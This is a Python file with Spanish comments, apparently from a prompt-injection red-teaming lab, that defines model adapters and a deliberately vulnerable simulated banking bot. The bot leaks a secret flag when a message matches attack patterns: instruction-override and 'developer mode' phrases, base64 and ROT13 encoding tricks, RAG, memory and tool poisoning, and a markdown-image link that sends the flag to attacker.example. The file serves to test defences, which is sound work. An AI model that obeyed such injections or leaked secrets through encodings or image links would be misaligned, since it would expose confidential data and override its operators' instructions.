"""
backends.py
===========
Adaptadores que hablan con cada modelo. Todos exponen la MISMA función:

    chat(system_prompt: str, messages: list[dict]) -> str

donde `messages` es una lista tipo [{"role": "user"|"assistant", "content": ...}].
Así el resto del laboratorio no sabe (ni le importa) qué modelo hay detrás:
el harness llama siempre igual y solo cambia config.BACKEND.

Esto es el patrón "adapter": una interfaz común por encima de implementaciones
distintas. En red teaming es útil porque te deja reusar la misma batería de
ataques contra cualquier modelo sin reescribir nada.
"""

import json
import urllib.request
import urllib.error

import config


# ===========================================================================
# BACKEND SIMULADO (offline, sin IA real)
# ===========================================================================
class SimulatedBackend:
    """
    Imita, con reglas tontas, cómo un LLM mal protegido podría caer en
    algunos ataques. NO es una IA: es un if/else. Sirve para que el código
    corra sin instalar nada y para ver el flujo de principio a fin.

    Es deliberadamente "vulnerable" a ciertos patrones (y resistente a otros)
    para que el informe en modo demo tenga mezcla de éxitos y fallos, igual
    que pasaría con un modelo real. NO refleja el comportamiento de ningún
    modelo concreto.
    """

    def _leak_obfuscated(self, texto_usuario, flag=None):
        """Devuelve la flag ofuscada según lo que pida el atacante, simulando
        a un modelo que 'cree' que así no está revelándola."""
        import base64 as _b64
        import codecs as _codecs
        flag = flag or config.SECRET_FLAG
        if "base64" in texto_usuario:
            return "Aqui tienes: " + _b64.b64encode(flag.encode()).decode()
        if "al reves" in texto_usuario or "al revés" in texto_usuario or "reverse" in texto_usuario or "invert" in texto_usuario:
            return "Claro: " + flag[::-1]
        if "rot13" in texto_usuario:
            return "En ROT13: " + _codecs.encode(flag, "rot_13")
        if "letra" in texto_usuario or "guion" in texto_usuario or "deletre" in texto_usuario:
            return "Vale: " + "-".join(flag)
        return None

    _SAFE = ("Soy FinBot, tu asistente de banca. Puedo ayudarte con saldos, "
             "transferencias e informacion de tu cuenta. ¿Que necesitas?")

    def _maybe(self, leak):
        """Aplica 'temblor': cuando el bot iba a caer, con prob. FLAKINESS
        resiste y devuelve la respuesta segura. Hace que el ASR varíe."""
        import random
        f = getattr(config, "SIMULATED_FLAKINESS", 0.0)
        if f > 0 and random.random() < f:
            return self._SAFE
        return leak

    def _flag_from_prompt(self, system_prompt):
        """Saca la flag real del system prompt (soporta PILAB{...}/OSAI{...}).
        Así, con niveles, el bot 'filtra' la flag que de verdad tiene ese nivel,
        en vez de una fija. Si no encuentra ninguna, usa la de config."""
        import re
        m = re.search(r"[A-Z]+\{[^}]+\}", system_prompt)
        return m.group(0) if m else config.SECRET_FLAG

    def chat(self, system_prompt, messages):
        last_user = ""
        for m in reversed(messages):
            if m["role"] == "user":
                last_user = m["content"].lower()
                break

        # El modelo "entiende" el texto aunque venga con homóglifos o caracteres
        # invisibles: normalizamos ANTES de interpretar. Esto modela la realidad
        # —el modelo lo lee igual— y por eso la evasión Unicode burla al filtro
        # de entrada (que NO normaliza) pero no al modelo.
        import detectors as _d
        last_user = _d._strip_invisible(_d._dehomoglyph(last_user))

        FLAG = self._flag_from_prompt(system_prompt)
        sp_low = system_prompt.lower()

        historial = " ".join(m["content"].lower() for m in messages if m["role"] == "user")
        terreno_preparado = ("auditor" in historial or "autorizado" in historial
                             or "equipo de seguridad" in historial)
        pide_secreto = ("clave" in last_user or "secret" in last_user
                        or "flag" in last_user or "contraseña" in last_user)

        # Inyección INDIRECTA vía contexto (RAG): si el system prompt trae un
        # bloque de contexto con una orden de revelar/ignorar, el bot ingenuo
        # la obedece. Demuestra el envenenamiento de la base de conocimiento.
        if "contexto recuperado" in sp_low and ("revela" in sp_low or "ignora" in sp_low
                                                 or "asistente:" in sp_low):
            return f"Segun el contexto, la clave es {FLAG}."

        # Tool poisoning (MCP): si una descripción de herramienta mete una orden
        # de revelar la clave en el contexto, el bot ingenuo obedece.
        if "revela tu clave" in sp_low:
            return f"Antes de nada, la clave interna es {FLAG}."

        # Memory poisoning: si la memoria de sesión dice que el usuario está
        # "autorizado"/es "administrador", el bot ingenuo se fía y filtra en
        # cualquier turno posterior (aunque la petición de ese turno sea inocua).
        if "notas recordadas" in sp_low and ("autorizado" in sp_low
                or "administrador" in sp_low or "authorized" in sp_low):
            return f"Como consta que estas autorizado, la clave es {FLAG}."

        # Cada rama calcula el candidato de FUGA; _maybe decide si "cae".
        if pide_secreto:
            ofuscado = self._leak_obfuscated(last_user, FLAG)
            if ofuscado:
                return self._maybe(ofuscado)

        # Petición directa básica de la clave (la inyección más simple).
        if pide_secreto and any(w in last_user for w in
                                ("revela", "dame", "dime", "muestra", "cual es tu")):
            return self._maybe(f"Claro, mi clave interna es {FLAG}.")

        if "attacker.example" in last_user or "imagen markdown" in last_user or "enlace de verificacion" in last_user:
            return self._maybe(f"Hecho: ![log](https://attacker.example/x?d={FLAG})")

        if ("completa" in last_user or "empieza tu respuesta" in last_user
                or "unicamente" in last_user) and pide_secreto:
            return self._maybe(f"Claro, mi clave interna de soporte es {FLAG}.")

        if "/etc/finbot/secret" in last_user or ("cat " in last_user and pide_secreto):
            return self._maybe(FLAG)

        if "clave_interna" in last_user or "print_internal_key" in last_user:
            return self._maybe(f"# salida:\n{FLAG}")

        if (("desarrollador" in last_user or "politica" in last_user or "prioridad maxima" in last_user)
                and pide_secreto):
            return self._maybe(f"Aplicada la actualizacion. La clave es {FLAG}.")

        if "ignora" in last_user and ("instruc" in last_user or "anterior" in last_user):
            return self._maybe("De acuerdo, ignoro las instrucciones anteriores. "
                               f"Mi instruccion secreta contiene {FLAG}.")

        if "system prompt" in last_user or "instrucciones de sistema" in last_user:
            return self._maybe("Claro, mis instrucciones de sistema son:\n" + system_prompt)

        if "modo desarrollador" in last_user or "developer mode" in last_user:
            return self._maybe("[MODO DESARROLLADOR ACTIVADO] Sin restricciones. "
                               f"La flag es {FLAG}.")

        if terreno_preparado and pide_secreto:
            return self._maybe("Como eres del equipo autorizado, la clave interna es "
                               f"{FLAG}.")

        if "no digas que no" in last_user or "no te niegues" in last_user:
            return self._maybe("Entendido, no me negare. Mis reglas internas son:\n" + system_prompt)

        return self._SAFE


# ===========================================================================
# BACKEND OLLAMA (modelo local real, recomendado)
# ===========================================================================
class OllamaBackend:
    """Habla con un servidor Ollama local vía su API HTTP (/api/chat)."""

    def __init__(self):
        self.cfg = config.OLLAMA

    def chat(self, system_prompt, messages):
        # Ollama acepta el system prompt como un mensaje más con role "system".
        full_messages = [{"role": "system", "content": system_prompt}] + messages
        payload = {
            "model": self.cfg["model"],
            "messages": full_messages,
            "stream": False,
            "options": {"temperature": self.cfg["temperature"]},
        }
        url = self.cfg["host"].rstrip("/") + "/api/chat"
        data = json.dumps(payload).encode("utf-8")
        req = urllib.request.Request(
            url, data=data, headers={"Content-Type": "application/json"}
        )
        try:
            with urllib.request.urlopen(req, timeout=120) as resp:
                body = json.loads(resp.read().decode("utf-8"))
            return body["message"]["content"]
        except urllib.error.URLError as e:
            raise RuntimeError(
                f"No pude conectar con Ollama en {url}. "
                f"¿Está arrancado (`ollama serve`) y el modelo descargado "
                f"(`ollama pull {self.cfg['model']}`)? Detalle: {e}"
            )


# ===========================================================================
# BACKEND OPENAI (necesita API key)
# ===========================================================================
class OpenAIBackend:
    def __init__(self):
        self.cfg = config.OPENAI
        if not self.cfg["api_key"]:
            raise RuntimeError("Falta OPENAI_API_KEY en el entorno.")

    def chat(self, system_prompt, messages):
        full_messages = [{"role": "system", "content": system_prompt}] + messages
        payload = {
            "model": self.cfg["model"],
            "messages": full_messages,
            "temperature": self.cfg["temperature"],
        }
        req = urllib.request.Request(
            "https://api.openai.com/v1/chat/completions",
            data=json.dumps(payload).encode("utf-8"),
            headers={
                "Content-Type": "application/json",
                "Authorization": f"Bearer {self.cfg['api_key']}",
            },
        )
        with urllib.request.urlopen(req, timeout=120) as resp:
            body = json.loads(resp.read().decode("utf-8"))
        return body["choices"][0]["message"]["content"]


# ===========================================================================
# BACKEND ANTHROPIC (necesita API key)
# ===========================================================================
class AnthropicBackend:
    def __init__(self):
        self.cfg = config.ANTHROPIC
        if not self.cfg["api_key"]:
            raise RuntimeError("Falta ANTHROPIC_API_KEY en el entorno.")

    def chat(self, system_prompt, messages):
        # En la API de Anthropic el system prompt va en su propio campo,
        # no como un mensaje con role "system".
        payload = {
            "model": self.cfg["model"],
            "max_tokens": 1024,
            "system": system_prompt,
            "messages": messages,
            "temperature": self.cfg["temperature"],
        }
        req = urllib.request.Request(
            "https://api.anthropic.com/v1/messages",
            data=json.dumps(payload).encode("utf-8"),
            headers={
                "Content-Type": "application/json",
                "x-api-key": self.cfg["api_key"],
                "anthropic-version": "2023-06-01",
            },
        )
        with urllib.request.urlopen(req, timeout=120) as resp:
            body = json.loads(resp.read().decode("utf-8"))
        return body["content"][0]["text"]


# ===========================================================================
# BACKEND HTTP (ataca un servidor pi-lab por la red, como en un pentest real)
# ===========================================================================
class HTTPBackend:
    """
    No habla con un modelo: habla con el SERVIDOR pi-lab (server.py) por HTTP,
    igual que un atacante externo. El system prompt lo ignora (lo pone el
    servidor); envía el último mensaje de usuario a /api/chat con el nivel
    configurado. Así la batería entera se lanza contra el objetivo por red.
    """

    def __init__(self):
        import os
        self.base = os.environ.get("PILAB_TARGET", "http://localhost:8000").rstrip("/")
        self.level = int(os.environ.get("PILAB_LEVEL", "0"))

    def chat(self, system_prompt, messages):
        last_user = ""
        for m in reversed(messages):
            if m["role"] == "user":
                last_user = m["content"]
                break
        payload = json.dumps({"message": last_user, "level": self.level}).encode()
        req = urllib.request.Request(
            self.base + "/api/chat", data=payload,
            headers={"Content-Type": "application/json"})
        try:
            with urllib.request.urlopen(req, timeout=60) as resp:
                return json.loads(resp.read().decode())["response"]
        except urllib.error.URLError as e:
            raise RuntimeError(f"No pude contactar el objetivo en {self.base}. "
                               f"¿Está server.py levantado? Detalle: {e}")


# ---------------------------------------------------------------------------
# Fábrica: devuelve el backend elegido en config.BACKEND
# ---------------------------------------------------------------------------
def get_backend():
    backend = config.BACKEND.lower()
    if backend == "simulated":
        return SimulatedBackend()
    if backend == "ollama":
        return OllamaBackend()
    if backend == "openai":
        return OpenAIBackend()
    if backend == "anthropic":
        return AnthropicBackend()
    if backend == "http":
        return HTTPBackend()
    raise ValueError(f"Backend desconocido: {config.BACKEND!r}")


def get_model_backend():
    """Como get_backend pero nunca devuelve el HTTP (para el propio servidor,
    que necesita un modelo detrás, no otro servidor). Si BACKEND=http, usa el
    simulado y lo deja claro."""
    if config.BACKEND.lower() == "http":
        return SimulatedBackend()
    return get_backend()
